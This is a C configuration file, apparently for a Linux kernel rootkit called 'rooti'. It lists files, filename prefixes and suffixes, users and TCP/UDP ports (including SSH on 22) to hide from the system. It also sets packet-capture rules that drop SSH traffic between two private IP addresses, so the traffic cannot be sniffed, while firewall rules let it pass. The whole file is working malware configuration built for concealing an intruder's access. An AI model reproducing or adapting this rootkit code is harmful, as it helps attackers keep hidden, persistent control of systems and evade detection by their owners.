#include <linux/array_size.h>
#include <linux/in.h>
#include "config.h"

#define ARRAY_INIT(name, buf) .name = buf, .name##_len = ARRAY_SIZE(buf)

static const char *rooti_hidden_files[] = {"hideme.txt", "dontshowme.txt"};
static const char *rooti_hidden_files_prefixes[] = {"secret_", "classified_"};
static const char *rooti_hidden_files_suffixes[] = {"_secret.txt", "_classified.txt"};
static const char *rooti_hidden_users[] = {"omri", "omre"};
static unsigned short rooti_hidden_tcp_ports[] = {22, 2049};
static unsigned short rooti_hidden_udp_ports[] = {161, 162};

static struct rooti_net_rule rooti_pcap_rules[] = {
    { .saddr = { 0xc0a8016c, 0xFFFFFFFF }, .daddr = { 0xc0a8017d, 0xFFFFFFFF }, .protocol = IPPROTO_TCP, .dport = 22, .action = ROOTI_PACKET_DROP },
    { .saddr = { 0xc0a8017d, 0xFFFFFFFF }, .daddr = { 0xc0a8016c, 0xFFFFFFFF }, .protocol = IPPROTO_TCP, .sport = 22, .action = ROOTI_PACKET_DROP },
};

static struct rooti_net_rule rooti_firewall_rules[] = {
    { .saddr = { 0xc0a8016c, 0xFFFFFFFF }, .daddr = { 0xc0a8017d, 0xFFFFFFFF }, .protocol = IPPROTO_TCP, .dport = 22, .action = ROOTI_PACKET_ACCEPT },
    { .saddr = { 0xc0a8017d, 0xFFFFFFFF }, .daddr = { 0xc0a8016c, 0xFFFFFFFF }, .protocol = IPPROTO_TCP, .sport = 22, .action = ROOTI_PACKET_ACCEPT },
};

const struct rooti_config rooti_config = {
    ARRAY_INIT(hidden_files, rooti_hidden_files),
    ARRAY_INIT(hidden_files_prefixes, rooti_hidden_files_prefixes),
    ARRAY_INIT(hidden_files_suffixes, rooti_hidden_files_suffixes),
    ARRAY_INIT(hidden_users, rooti_hidden_users),
    ARRAY_INIT(hidden_tcp_ports, rooti_hidden_tcp_ports),
    ARRAY_INIT(hidden_udp_ports, rooti_hidden_udp_ports),
    .pcap_policy = {
        .type = ROOTI_NET_POLICY_BLACKLIST,
        ARRAY_INIT(rules, rooti_pcap_rules)
    },
    .firewall_policy = {
        .type = ROOTI_NET_POLICY_BLACKLIST,
        ARRAY_INIT(rules, rooti_firewall_rules)
    },
};
